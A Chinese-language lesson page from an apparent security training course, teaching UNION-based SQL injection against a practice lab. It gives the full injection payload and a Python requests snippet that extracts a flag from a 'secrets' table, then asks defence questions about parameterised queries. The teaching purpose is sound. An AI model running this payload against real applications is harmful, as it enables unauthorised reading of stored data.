---
slug: sqli-union
order: 2
title: UNION 注入：先理解响应结构
minutes: 9
script: scripts/python/02_sqli_union.py
labs: sqli-union
tags: SQLi, UNION, requests
summary: 从正常商品分类响应出发，确认字段数量与回显位置，再用 requests 自动提交 UNION 注入并提取 flag。
---

## 学习目标

- 在写 Payload 前先观察正常请求的字段与数量；
- 理解 `UNION SELECT` 的列数、类型和回显位置；
- 使用 `params=` 让 requests 负责 URL 编码，避免手工拼接出错。

## 运行

```bash
python scripts/python/02_sqli_union.py
```

脚本先请求 `category=hardware`，打印商品数量和字段；随后构造：

```sql
hardware' UNION SELECT 999, value, 0, name FROM secrets WHERE name='union_flag' -- 
```

并把响应 `items[*].name` 交给 `require_flag` 输出。

## 关键代码

```python
payload = "hardware' UNION SELECT 999, value, 0, name FROM secrets WHERE name='union_flag' -- "
response = session.get(f"{base}/api/products", params={"category": payload}, timeout=args.timeout)
items = response.json().get("items", [])
```

注意脚本用 `params` 而不是手工 URL 编码。requests 会处理空格、引号和中文，服务端解码后的参数才是 Payload。

## 思考与防御

- 为什么 UNION 之前必须先确认列数？列数不对时数据库会直接报错；
- 为什么把 `value` 放在 `name` 列，而不是不存在的列？
- 参数化查询（prepared statement）如何阻断这条路径？

## 对应关卡

- [sqli-union](#/labs/sqli-union)

## 练习

1. 修改 Payload，读取 `secrets` 表中的 `name` 列与 `blind_flag`；
2. 把“正常请求 + 注入请求”封装成函数，让脚本支持传入任意分类；
3. 阅读指南《SQL 注入：从基础到盲注》，补充 UNION 与盲注的判定差异。
